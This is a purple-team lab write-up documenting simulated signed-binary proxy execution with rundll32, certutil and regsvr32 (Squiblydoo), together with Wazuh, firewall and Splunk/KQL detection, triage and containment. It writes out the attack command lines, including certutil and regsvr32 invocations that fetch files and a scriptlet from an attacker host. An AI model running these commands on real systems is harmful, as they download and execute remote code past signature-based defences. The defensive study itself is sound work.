# AGC-015 — Signed Binary Proxy Execution (`rundll32`, `certutil` Ingress & `regsvr32` Squiblydoo `RCE`)

<p align="center">
  <img alt="Category" src="https://img.shields.io/badge/Category-02--Execution-0F766E?style=for-the-badge&labelColor=0B1220">
  <img alt="MITRE" src="https://img.shields.io/badge/MITRE-T1218.011%20%C2%B7%20T1218.010%20%C2%B7%20T1105%20%C2%B7%20T1059.003-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Verdict" src="https://img.shields.io/badge/Verdict-True%20Positive-critical?style=for-the-badge&labelColor=0B1220">
  <img alt="Confidence" src="https://img.shields.io/badge/Confidence-Critical-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Methodology" src="https://img.shields.io/badge/Purple%20Team-Red%20%2B%20Blue%20Live-success?style=for-the-badge&labelColor=0B1220">
</p>

> **Role Attribution & Engineering Transparency:**  
> * **Live Red+Blue Execution, SIEM Triage & Incident Investigation:** Executed end-to-end by **Ali Hayder Fawzi (TOOSHY2)** acting as **SOC Tier-1 / Tier-2 Analyst**.  
> * **Tier-3 SIEM Infrastructure & Defensive Scripting Assistance:** The custom **Wazuh SOC Operations Dashboard** ([`docs/05-wazuh-soc-dashboard-and-rules.md`](../../../docs/05-wazuh-soc-dashboard-and-rules.md)), Tier-3 rules (`100115`, `100125`, `100128`), and Blue Team automation helpers ([`Investigate-LOLBinProxy.ps1`](tools/Investigate-LOLBinProxy.ps1), [`Contain-AGC015.ps1`](tools/Contain-AGC015.ps1), and [`agc015-signed-binary-proxy.yml`](detections/agc015-signed-binary-proxy.yml)) were developed with **AI engineering assistance acting in a SOC Tier-3 / Detection Engineering role** under Ali's architectural direction, live testing, and review.

---

## 1. Executive Incident Brief & Case Metadata

| Case Attribute | Specification / Verified Value |
|:---|:---|
| **Incident ID** | `AGC-015` (`T100-015` — **Category `02-execution`, Case 5 of 8**) |
| **Primary Techniques** | `T1218.011` (Rundll32) · `T1218.010` (Regsvr32 / Squiblydoo) · `T1105` (Ingress Tool Transfer via Certutil) |
| **Supporting Techniques** | `T1059.003` (Windows Command Shell spawned by `regsvr32.exe`) · `T1071.001` (Web Protocols: HTTP) |
| **Pyramid of Pain Level** | **Level 6 — TTPs (Tough!)** — Command-line & parent-child behavioral detection defeating Microsoft-signed LOLBin trust |
| **Investigating Analyst** | **Ali Hayder Fawzi (TOOSHY2)** |
| **Execution Window** | `2026-12-13` — `10:41` to `11:09 UTC` |
| **Target Endpoint** | `COMPROMISED-HOST-01` / `COMPROMISED-01` (`10.10.10.103` — `ASHFORDGROVE\Administrator`, Wazuh Agent `004`) |
| **Adversary Host (Red)** | `EXT-ATTACKER-SIM` (`10.10.40.10:80` — hosting `/agc015-stage2.txt` & `/agc015-stage2.sct`) |
| **Perimeter Firewall** | `OPNsense-FW` (`10.10.10.1` — LAN `em1` rule `P14-RuleA`, `rulenr 121`) |
| **SIEM & Custom Rules** | `WAZUH-SIEM-01` (`10.10.30.10`) — Rules **`100125` (Lvl 13 Proxy Shell Spawn)**, **`100115` (Lvl 11)** & **`100128` (Lvl 12 Defender)** |
| **Triage Verdict** | **True Positive (Confirmed Multi-LOLBin Proxy Execution, Remote Squiblydoo Child Shell & Defense-in-Depth Alerts)** |
| **Triage Confidence** | **Critical** (`100%` precision — `0` FP on benign `rundll32 user32.dll` control, exact 5-tuple correlation across Sysmon EID 1/3, OPNsense `srcport 54993`, Wazuh, Defender, and Kali `http.log`) |
| **MITRE Navigator Layer** | [`AGC-015.json`](../../../MITRE-Mapping/layers/AGC-015.json) |
| **Kill-Chain Context** | ◀ [`AGC-014`](../AGC-014-executable-from-temp/README.md) (Executable From Temp) · ▶ [`AGC-016`](../AGC-016-wmi-process-creation/README.md) (WMI Process Creation) |

### Executive Summary
After demonstrating in `AGC-014` how unsigned custom executables are caught via Authenticode checks, Scenario **AGC-015** pivots to **Living-off-the-Land Binaries (LOLBins)** — abusing **100% legitimate, Microsoft-signed Windows system tools** (`rundll32.exe`, `certutil.exe`, and `regsvr32.exe`) as execution and ingress proxies:

1. **Benign Precision Control (`0 False Positives`):** Invoked legitimate `rundll32.exe user32.dll,UpdatePerUserSystemParameters` — verified **zero alerts** from Rules `100115` and `100125`.
2. **Vector A — `rundll32.exe` JavaScript/MSHTML Proxy (`T1218.011`):** Launched `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();close()` (`PID 1400`, `10:46:55Z`, via `C:\Temp\agc015-run.cmd`). Triggered **Wazuh Rule `100115` (Level 11)** and **Windows Defender behavioral telemetry (`Rule 100128`)**.
3. **Vector B — `certutil.exe` LOLBin Ingress Tool Transfer (`T1105`):** Pulled `http://10.10.40.10/agc015-stage2.txt` into `C:\Windows\Temp\agc015-certutil.txt` (`PID 4968`, `10:46:56Z`). Captured in **Wazuh (`100115`)**, **Sysmon EID 3** (`srcports 54991/54992`), **OPNsense `P14-RuleA`**, and **Kali `/opt/attacker/logs/http.log`** with the unmistakable **`Microsoft-CryptoAPI/10.0`** + **`CertUtil URL Agent`** User-Agents!
4. **Vector C — `regsvr32.exe` Squiblydoo Remote COM Scriptlet RCE (`T1218.010` + `T1059.003`):** Executed `regsvr32.exe /s /n /u /i:http://10.10.40.10/agc015-stage2.sct scrobj.dll` (`PID 9504`, `10:46:56.624Z`, Doc `oj4Cb6IBQNVPGHOHWMyq`). `regsvr32.exe` connected from **`10.10.10.103:54993 -> 10.10.40.10:80`** (`Trident/7.0` UA, exact match in Sysmon EID 3 & OPNsense modal `id: 21748`), parsed the remote XML scriptlet, and **spawned `cmd.exe` (`PID 3840`)** — immediately firing **Tier-3 Hardening Rule `100125` (Level 13, Doc `oz4Cb6IBQNVPGHOHWMyq`)**!
5. **Defense-in-Depth & Containment:** **`Investigate-LOLBinProxy.ps1`** proved all three binaries are **`Valid (Microsoft Windows)`** (confirming why file-hash reputation cannot stop LOLBins), documented live **Windows Defender EID 1116/1117** alerts arriving in Wazuh (`Rule 100128`), and audited **`AppIDSvc: Stopped`** (no AppLocker DLL rules blocking `mshtml`/`scrobj`). **`Contain-AGC015.ps1`** purged the attacker URL from the hidden **Certutil Cryptnet URL cache** and quarantined all 3 artifacts with SHA-256 digests.

---

## 2. Multi-Vector LOLBin Matrix & Full End-to-End Correlation Graph

### Four-Vector LOLBin Test Matrix

| Test Vector | LOLBin & Invocation (`UTC`) | Signature Status | Network Egress (`EID 3` + Kali UA) | Wazuh Rule & Result |
|:---|:---|:---:|:---|:---|
| **0. Control (`0 FP`)** | `rundll32.exe user32.dll,UpdatePerUserSystemParameters` | `Valid (Microsoft)` | None | **None (`0 FP`)** — Verified Precision |
| **A. Rundll32 Proxy** | `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "...` (`PID 1400`, `10:46:55Z`) | `Valid (Microsoft)` | None (inline Trident JS) | **`100115` (Lvl 11)** + **Defender `100128` (Lvl 12)** |
| **B. Certutil Ingress** | `certutil.exe -urlcache -split -f http://10.10.40.10/agc015-stage2.txt ...` (`PID 4968`, `10:46:56Z`) | `Valid (Microsoft)` | `:54991/54992 ➔ :80` · **`CertUtil URL Agent`** + **`Microsoft-CryptoAPI/10.0`** | **`100115` (Lvl 11)** + **Defender `100128`** + OPNsense + Kali |
| **C. Regsvr32 Squiblydoo** | `regsvr32.exe /s /n /u /i:http://10.10.40.10/agc015-stage2.sct scrobj.dll` (`PID 9504` ➔ `cmd.exe PID 3840`, `10:46:56Z`) | `Valid (Microsoft)` | **`:54993 ➔ :80`** · **`MSIE 7.0 / Trident/7.0`** | **`100115` (Lvl 11)** + **`100125` (Lvl 13 Child Shell!)** + Defender + OPNsense |

### End-to-End LOLBin Proxy & 5-Tuple Network Correlation Graph

```mermaid
flowchart TB
    PS0["powershell.exe · PID 10168<br/>ASHFORDGROVE\Administrator"]
    VA["cmd.exe (4196) -> rundll32.exe (PID 1400)<br/>javascript:..\mshtml,RunHTMLApplication<br/>Rule 100115 (Lvl 11) + Defender 100128"]
    VB["certutil.exe · PID 4968 (10:46:56Z)<br/>-urlcache -split -f /agc015-stage2.txt<br/>Rule 100115 (Lvl 11) · UA: CertUtil URL Agent"]
    VC["regsvr32.exe · PID 9504 (10:46:56.624Z)<br/>/s /n /u /i:http://.../agc015-stage2.sct scrobj.dll<br/>Rule 100115 (Lvl 11 · Doc oj4Cb6...)"]
    CHILD["cmd.exe · PID 3840 (10:46:56.883Z)<br/>/c echo AGC-015-regsvr32-squiblydoo-verified<br/>Rule 100125 (Lvl 13 · Doc oz4Cb6...)"]
    FW["OPNsense-FW · 10.10.10.1 (10:46:58)<br/>em1 IN PASS · 10.10.10.103:54993 -> 10.10.40.10:80<br/>P14-RuleA (id 21748 · rulenr 121)"]
    KALI["EXT-ATTACKER-SIM · 10.10.40.10:80<br/>GET /agc015-stage2.txt & /agc015-stage2.sct<br/>3 Distinct Windows UAs Logged"]

    PS0 -->|"Vector A"| VA
    PS0 -->|"Vector B"| VB
    PS0 -->|"Vector C"| VC
    VB -->|"EID 3 :54991/54992"| FW
    VC -->|"EID 3 :54993"| FW
    FW -->|"TCP/80"| KALI
    VC -->|"Squiblydoo VBScript RCE"| CHILD

    classDef parent fill:#0B1F2A,stroke:#2DD4BF,color:#CCFBF1
    classDef crit fill:#3B0D18,stroke:#F43F5E,color:#FFE4E6
    classDef net fill:#2A1D0B,stroke:#F59E0B,color:#FEF3C7
    class PS0 parent
    class VA,VB,VC,CHILD crit
    class FW,KALI net
```

---

## 3. Hands-On Execution & Forensic Evidence (11 Live Captures)

### Step 1: Adversary Stage-2 Payloads Ready (`EXT-ATTACKER-SIM`)
`EXT-ATTACKER-SIM` (`10.10.40.10`) served both `/agc015-stage2.txt` (`AGC-015-certutil-lolbin-ingress-verified`) and `/agc015-stage2.sct` (benign XML COM scriptlet executing `cmd.exe /c echo AGC-015-regsvr32-squiblydoo-verified >> C:\Windows\Temp\agc015.txt`):

![Kali Certutil Text & Regsvr32 SCT Payloads](screenshots/AGC-015-1.png)
*Figure 1: `EXT-ATTACKER-SIM` (`10.10.40.10`) verifying `/agc015-stage2.txt` and the remote COM Scriptlet `/agc015-stage2.sct` (`AGC015SquiblydooTest`).*

---

### Step 2: Four-Vector Execution & Kali HTTP Forensic User-Agents
On `COMPROMISED-HOST-01`, the legitimate `rundll32 user32.dll` control ran first, followed by all three LOLBin proxy vectors (`rundll32 javascript:`, `certutil -urlcache`, and `regsvr32 scrobj.dll`). Both `C:\Windows\Temp\agc015-certutil.txt` and `C:\Windows\Temp\agc015.txt` confirmed full end-to-end execution:

![Four-Vector LOLBin Execution on Victim Endpoint](screenshots/AGC-015-2.png)
*Figure 2: Elevated PowerShell on `COMPROMISED-HOST-01` executing the benign control plus Vectors A, B, and C, confirming `CertUtil: -URLCache command completed successfully`, `AGC-015-certutil-lolbin-ingress-verified`, and `AGC-015-regsvr32-squiblydoo-verified`.*

On `EXT-ATTACKER-SIM` (`10.10.40.10`), `/opt/attacker/logs/http.log` captured **three distinct Windows-native LOLBin User-Agents** at `10:46:58Z` (`Microsoft-CryptoAPI/10.0`, `CertUtil URL Agent`, and `MSIE 7.0 / Trident/7.0` from `regsvr32/scrobj.dll`):

![Kali HTTP Sink Log Capturing 3 Windows LOLBin User-Agents](screenshots/AGC-015-3.png)
*Figure 3: `EXT-ATTACKER-SIM` (`tail -n 10 /opt/attacker/logs/http.log`) capturing `GET /agc015-stage2.txt` (`Microsoft-CryptoAPI/10.0` + `CertUtil URL Agent`) and `GET /agc015-stage2.sct` (`Mozilla/4.0 ... MSIE 7.0 ... Trident/7.0`) from `10.10.10.103`.*

---

### Step 3: Live Wazuh SOC Dashboard Surge (Custom Rules + Defender Defense-in-Depth)
Refreshing **Ashford Grove SOC — Tier-1 Execution & Alert Triage Operations** (`10:49 UTC`, `Last 15 minutes`) registered **`13` Actionable / High-Critical Alerts** and **`12` Custom Tier-3 Rules** isolated to `COMPROMISED-01` — surfacing **Rule `100125` (Level 13)**, **Rule `100115` (Level 11)**, and **Rule `100128` (Level 12 Windows Defender behavioral telemetry)** with **`0` false positives** on the legitimate `rundll32 user32.dll` control:

![Wazuh SOC Dashboard Live Surge](screenshots/AGC-015-4.png)
*Figure 4: Wazuh Tier-1 Operations Dashboard (`10:49 UTC`) displaying `13` Actionable / High-Critical Alerts, `12` Custom Tier-3 Rules (`100125` Lvl 13, `100115` Lvl 11, `100128` Lvl 12), and MITRE donut (`T1218.010`, `T1218.011`, `T1105`, `T1059`).*

---

### Step 4: Deep-Dive SIEM Triage — Tier-3 Rule `100125` (Level 13 Squiblydoo Child Shell)
Inspecting Wazuh Discover document **`oz4Cb6IBQNVPGHOHWMyq`** (`wazuh-alerts-4.x-2026.12.13`) proved `regsvr32.exe` (`PID 9504`) spawned `cmd.exe` (`PID 3840`) directly from the remote Kali `.sct` scriptlet:

| Wazuh / Sysmon Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Index** | `oz4Cb6IBQNVPGHOHWMyq` · `wazuh-alerts-4.x-2026.12.13` |
| **Rule ID / Level** | **`100125`** · **Level `13` (Critical)** · `firedtimes: 1` |
| **MITRE Mapping** | **`T1218.011`**, **`T1218.010`**, **`T1059`** (`Defense Evasion, Execution`) |
| **Parent Proxy** | `C:\Windows\System32\regsvr32.exe` (`PID: 9504`) — `/s /n /u /i:http://10.10.40.10/agc015-stage2.sct scrobj.dll` |
| **Spawned Child** | `C:\Windows\System32\cmd.exe` (`PID: 3840`, `OrigName: Cmd.Exe`) — `/c echo AGC-015-regsvr32-squiblydoo-verified >> C:\Windows\Temp\agc015.txt` |
| **User / Event UTC** | `ASHFORDGROVE\Administrator` (`IntegrityLevel: High`) · `2026-12-13 10:46:56.883 UTC` (`EventRecordID: 52778`) |

![Wazuh Discover Sysmon Fields for Rule 100125](screenshots/AGC-015-5.png)
*Figure 5: Wazuh Discover (`oz4Cb6IBQNVPGHOHWMyq`) showing `regsvr32.exe (PID 9504)` spawning `cmd.exe (PID 3840)` with full remote `.sct` parent command line and child echo payload.*

![Wazuh Discover Rule 100125 Level 13 Metadata](screenshots/AGC-015-6.png)
*Figure 6: Lower section of Discover document `oz4Cb6IBQNVPGHOHWMyq` confirming `rule.id: 100125`, `rule.level: 13`, and automatic MITRE tags (`T1218.011`, `T1218.010`, `T1059`).*

---

### Step 5: Deep-Dive SIEM Triage — Rule `100115` (Level 11 `regsvr32.exe` Squiblydoo Invocation)
Inspecting Discover document **`oj4Cb6IBQNVPGHOHWMyq`** confirmed Rule **`100115` (Level 11)** catching the parent `regsvr32.exe` (`PID 9504`) invocation `259 ms` before `cmd.exe` spawned:

![Wazuh Discover Sysmon Fields for Rule 100115](screenshots/AGC-015-7.png)
*Figure 7: Wazuh Discover (`oj4Cb6IBQNVPGHOHWMyq`) capturing `regsvr32.exe (PID 9504, OrigName: REGSVR32.EXE)` launched by `powershell.exe (PID 10168)` targeting `http://10.10.40.10/agc015-stage2.sct scrobj.dll`.*

![Wazuh Discover Rule 100115 Level 11 Metadata](screenshots/AGC-015-8.png)
*Figure 8: Lower section of Discover document `oj4Cb6IBQNVPGHOHWMyq` confirming `rule.id: 100115`, `rule.level: 11`, `firedtimes: 4`, and MITRE mapping (`T1218.011`, `T1218.010`, `T1105`).*

---

### Step 6: Exact 5-Tuple Perimeter Firewall Correlation (`OPNsense-FW`)
Drilling into **OPNsense ➔ Firewall: Log Files: Live View** (`10.10.10.1`) matched the exact ephemeral TCP source port **`54993`** opened by `regsvr32.exe` (`PID 9504`) in Sysmon EID 3:

- **Timestamp:** `2026-12-13T10:46:58` | **Action:** `pass` (`dir: in`, `interface: em1`, `id: 21748`)
- **5-Tuple:** `TCP 10.10.10.103:54993 ➔ 10.10.40.10:80`
- **Firewall Policy:** `P14-RuleA: COMPROMISED-01 -> EXT-ATTACKER-SIM tcp/80 (phishing/C2 HTTP)` (`rulenr: 121`, `rid: 058eec2141611cad425560edfdfa2920`, `seq: 3834193022`)

![OPNsense Live View Detailed Rule Info Modal](screenshots/AGC-015-9.png)
*Figure 9: OPNsense Live View Detailed Rule Info modal confirming `src: 10.10.10.103`, `srcport: 54993`, `dst: 10.10.40.10:80`, `action: pass`, and `label: P14-RuleA` at `10:46:58` alongside the earlier `certutil.exe` TCP/80 flows.*

---

### Step 7: Automated LOLBin Forensics, Authenticode Trust Proof & Defender Correlation
Executing **[`Investigate-LOLBinProxy.ps1`](tools/Investigate-LOLBinProxy.ps1)** (`11:08:29 UTC`) reconstructed all three LOLBin vectors + `regsvr32 -> cmd.exe` (`PID 3840`), proved all three OS binaries carry **`Valid` Microsoft Windows signatures**, correlated all 5 Sysmon EID 3 egress flows (`54987/54988/54991/54992` + `54993`), surfaced live Windows Defender behavioral detections (`EID 1116/1117`), and exposed the AppLocker DLL blocking gap (`AppIDSvc: Stopped`):

![Automated LOLBin Forensics, Authenticode Trust Proof & EID 3 Correlation](screenshots/AGC-015-10.png)
*Figure 10: `Investigate-LOLBinProxy.ps1` (`11:08:29 UTC`) proving all 3 abused binaries are `Valid` Microsoft-signed OS executables, correlating `regsvr32.exe -> cmd.exe`, all 5 Sysmon EID 3 flows (`:54993`), Windows Defender behavioral EID 1116/1117 alerts, and `AppIDSvc: Stopped`.*

---

### Step 8: Active Containment, Certutil Cache Purge & SHA-256 Chain of Custody
Executing **[`Contain-AGC015.ps1`](tools/Contain-AGC015.ps1)** (`11:09:02 UTC`) confirmed `0` lingering malicious proxy processes, purged `http://10.10.40.10/agc015-stage2.txt` from the hidden **Certutil Cryptnet URL Cache**, verified `0` Registry Run keys, and quarantined all 3 artifacts with SHA-256 digests:

![Active Containment, Certutil Cache Purge & SHA-256 Quarantine](screenshots/AGC-015-11.png)
*Figure 11: `Contain-AGC015.ps1` (`11:09:02 UTC`) purging the Certutil Cryptnet URL cache, quarantining `agc015-run.cmd`, `agc015-certutil.txt`, and `agc015.txt` with SHA-256 hashes, and confirming `Original staging paths clean: True`.*

> **Analyst Tuning Insight (Real-World Persistence Sweep Calibration):** Notice in `[2/4]` of Figure 11 that a broad Scheduled Task grep for `rundll32` flags `11` native Windows maintenance tasks (`PcaPatchDbTask`, `StartupAppTask`, `BfeOnServiceStartTypeChange`, etc.) that legitimately invoke signed system DLLs via `rundll32.exe`. In production hunting, analysts exclude `\Microsoft\Windows\*` baseline task paths and filter strictly on anomalous `CommandLine` flags (`javascript:`, `scrobj.dll`, `http://`, `\Temp\`).

---

## 4. Why File-Reputation Fails Against LOLBins (Authenticode Trust Proof)

Exported directly by `Investigate-LOLBinProxy.ps1` (`agc015-forensic-timeline.json`, `2026-12-13T11:08:30Z`):

| Abused Binary | Authenticode Status | Publisher Subject | Verified System32 SHA-256 | Why Detection Must Inspect `CommandLine` |
|:---|:---:|:---|:---|:---|
| `C:\Windows\System32\rundll32.exe` | **`Valid`** | `CN=Microsoft Windows, O=Microsoft Corporation` | `DABB3C0A...6661956A` | Hash & signature are 100% trusted; only `javascript:` / `mshtml,RunHTMLApplication` reveals abuse. |
| `C:\Windows\System32\regsvr32.exe` | **`Valid`** | `CN=Microsoft Windows, O=Microsoft Corporation` | `983BDEF4...5D523722` | Legitimate COM registrar; only `/i:http(s)://... scrobj.dll` and child shell spawning (`cmd.exe`) prove Squiblydoo. |
| `C:\Windows\System32\certutil.exe` | **`Valid`** | `CN=Microsoft Windows, O=Microsoft Corporation` | `541BB72A...52501CFB` | Legitimate PKI tool; only `-urlcache -split -f http://...` and `CertUtil URL Agent` prove ingress transfer. |

---

## 5. Multi-SIEM Portable Detection Engineering

### 5.1 Portable Sigma Rule (YAML)
Stored at [`detections/agc015-signed-binary-proxy.yml`](detections/agc015-signed-binary-proxy.yml) (detects `rundll32` JS/MSHTML proxy, `regsvr32` Squiblydoo `scrobj.dll`, `certutil` URL ingress, and proxy-spawned child shells).

### 5.2 Splunk SPL (`index=sysmon EventCode=1`)
```spl
index=sysmon EventCode=1
| where (match(lower(Image), "\\\\(rundll32|regsvr32|certutil)\\.exe$")
         AND match(lower(CommandLine), "(javascript:|vbscript:|mshtml|runhtmlapplication|scrobj\\.dll|-urlcache|http://|https://)"))
     OR (match(lower(ParentImage), "\\\\(rundll32|regsvr32)\\.exe$")
         AND match(lower(Image), "\\\\(cmd|powershell|pwsh|mshta)\\.exe$"))
| table _time host User ParentImage Image ProcessId CommandLine
| sort - _time
```

### 5.3 Microsoft Sentinel / Defender for Endpoint (KQL)
```kql
DeviceProcessEvents
| where Timestamp > ago(24h)
| where (FileName in~ ("rundll32.exe","regsvr32.exe","certutil.exe")
         and ProcessCommandLine has_any ("javascript:","vbscript:","mshtml","RunHTMLApplication","scrobj.dll","-urlcache","http://","https://"))
     or (InitiatingProcessFileName in~ ("rundll32.exe","regsvr32.exe")
         and FileName in~ ("cmd.exe","powershell.exe","pwsh.exe","mshta.exe"))
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine
| order by Timestamp desc
```

---

## 6. NIST SP 800-61r2 Incident Response & Enterprise Hardening

```
            PHASE 1: DETECTION & ANALYSIS (T0 - 5m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Multi-Layer SIEM & EDR Triage                    5-Tuple & UA Correlation
- Confirm Rules 100125 (Lvl 13),                 - Run Investigate-LOLBinProxy.ps1.
  100115 (Lvl 11) & Defender 100128.             - Match regsvr32 :54993 -> OPNsense.
- Validate 0 FP on legit rundll32.               - Confirm 3 LOLBin UAs in Kali log.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 2: CONTAINMENT & ERADICATION (T5m - 15m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Active LOLBin Containment                        Network & Cache Eradication
- Run Contain-AGC015.ps1:                        - Block 10.10.40.10:80 on OPNsense.
  * Terminate lingering proxy procs.             - Purge Certutil Cryptnet URL cache.
  * Quarantine 3 files w/ SHA-256.               - Hunt proxy for CertUtil URL Agent.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 3: RECOVERY & PREVENTION HARDENING
                               |
     +-------------------------+-------------------------+
     |                                                   |
Host Firewall & WDAC Hardening                   Persistence Baseline Tuning
- Block outbound HTTP/HTTPS from                 - Exclude \Microsoft\Windows\* baseline
  certutil, regsvr32, and rundll32.                tasks during rundll32 persistence hunts.
- Apply Microsoft Recommended Block Rules.
```

> **Lab Continuity Note:** Containment purged the Certutil URL cache and quarantined all 3 `AGC-015` artifacts while preserving host firewall & AppLocker settings so upcoming `02-execution` (`AGC-016` – `AGC-018`) scenarios remain unobstructed.

---

## 7. SOC L1 ➔ Tier 2 Escalation Ticket

```ini
[TICKET HANDOVER: TIER 1 -> TIER 2]
Ticket ID       : INC-AGC-015
Severity / Pri  : CRITICAL (P1 - Multi-LOLBin Proxy + RCE)
Triage Verdict  : True Positive (T1218.011/010 + T1105)
Assigned Analyst: Ali (TOOSHY2) | Shift UTC: 2026-12-13
Affected Host   : COMPROMISED-01 (10.10.10.103) \ Administrator
Adversary Infra : EXT-ATTACKER-SIM (10.10.40.10:80)

[INCIDENT SUMMARY]
Three Microsoft-signed LOLBins executed proxy payloads on
COMPROMISED-01: rundll32.exe javascript:/mshtml (PID 1400),
certutil.exe -urlcache ingress (PID 4968), and regsvr32.exe
Squiblydoo (PID 9504) which fetched /agc015-stage2.sct and
spawned child cmd.exe (PID 3840).

[TRIAGE & FORENSIC EVIDENCE]
• Wazuh Alerts  : Rule 100125 (Lvl 13), 100115 (Lvl 11), 100128.
• Precision Test: Legit rundll32 user32.dll gave 0 FP hits.
• 5-Tuple Proof : regsvr32 :54993 -> OPNsense -> Kali http.log.
• Distinct UAs  : CertUtil URL Agent & MSIE 7.0 / Trident/7.0.
• Trust Proof   : All 3 binaries Valid Microsoft-signed OS EXEs.
• Containment   : Certutil cache purged; 3 files SHA-256 saved.

[ACTION ITEMS FOR TIER 2]
[ ] Block 10.10.40.10:80 at OPNsense perimeter firewall.
[ ] Hunt proxy logs for CertUtil URL Agent & remote .sct URLs.
[ ] Block outbound HTTP/HTTPS from certutil/regsvr32/rundll32.
[ ] Deploy Microsoft Recommended Block Rules (WDAC/AppLocker).
[ ] Tune persistence sweep to baseline \Microsoft\Windows tasks.
```

---

## 8. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Verified Evidence & Observation | Verdict / Confidence |
|:---|:---|:---|:---|:---|
| **Defense Evasion (`TA0005`)** | `T1218.011` | System Binary Proxy Execution: Rundll32 | `rundll32.exe` (`PID 1400`) invoked with `javascript:"\..\mshtml,RunHTMLApplication"` — caught by Wazuh `100115` (Lvl 11) & Defender `100128`. | **True Positive / Critical** |
| **Defense Evasion (`TA0005`)** | `T1218.010` | System Binary Proxy Execution: Regsvr32 | `regsvr32.exe` (`PID 9504`, Doc `oj4Cb6IBQNVPGHOHWMyq`) fetched remote `/agc015-stage2.sct` via `scrobj.dll` (`srcport 54993` ➔ `10.10.40.10:80`). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.003` | Windows Command Shell | `regsvr32.exe` (`PID 9504`) spawned `cmd.exe` (`PID 3840`) via Squiblydoo VBScript — caught immediately by Tier-3 Rule `100125` (Lvl 13, Doc `oz4Cb6IBQNVPGHOHWMyq`). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1105` | Ingress Tool Transfer | `certutil.exe -urlcache -split -f` (`PID 4968`) downloaded `/agc015-stage2.txt` into `C:\Windows\Temp\agc015-certutil.txt` (`CertUtil URL Agent` in Kali log). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1071.001` | Application Layer: Web Protocols | Five outbound HTTP/80 flows across OPNsense `P14-RuleA` logged on Kali bearing `Microsoft-CryptoAPI/10.0`, `CertUtil URL Agent`, and `Trident/7.0` UAs. | **True Positive / High** |

---

## 9. Artifact & SHA-256 Chain of Custody

| Artifact / Binary | Path / Quarantine Location | SHA-256 Digest / Purpose |
|:---|:---|:---|
| `agc015-run.cmd` (Quarantined) | `C:\SOC-Quarantine\AGC-015\agc015-run.cmd.quarantined` | `FFE94AE482E99B4369CA3C85EAE6BDAB2ADF0D88E0B98F110B54F5DF0AA6BFFF` |
| `agc015-certutil.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-015\agc015-certutil.txt.quarantined` | `36A8AE815048548AF5F20EDFFFBD088271ACED36147BEFA7D9B8A8FB8C61633F` |
| `agc015.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-015\agc015.txt.quarantined` | `B41F39D30CCF154363108846B85A77A7A462B1A158AE46B1C4E809C131363C53` |
| `regsvr32.exe` (Abused System LOLBin) | `C:\Windows\System32\regsvr32.exe` (`Valid Microsoft`) | `983BDEF4BA8564F3EB8FF8C47B7194E21B127371CCE6D93E01C28B535D523722` |
| `certutil.exe` (Abused System LOLBin) | `C:\Windows\System32\certutil.exe` (`Valid Microsoft`) | `541BB72A4A204DF42B38EB74196D7C49B690480B02F23FCE07BCB52D52501CFB` |
| `rundll32.exe` (Abused System LOLBin) | `C:\Windows\System32\rundll32.exe` (`Valid Microsoft`) | `DABB3C0A6517701C5D5C4AE663D75005870EAFA201650D092648B8F36661956A` |
| [`Investigate-LOLBinProxy.ps1`](tools/Investigate-LOLBinProxy.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-015\` & Repo `tools/` | Blue Team LOLBin proxy, signature, EID 3, Defender & AppLocker/WDAC auditor |
| [`Contain-AGC015.ps1`](tools/Contain-AGC015.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-015\` & Repo `tools/` | Blue Team proxy termination, Certutil cache purge & SHA-256 quarantine utility |
| [`agc015-signed-binary-proxy.yml`](detections/agc015-signed-binary-proxy.yml) | Repo `detections/` | Portable Sigma detection rule + Splunk SPL & Sentinel KQL queries |
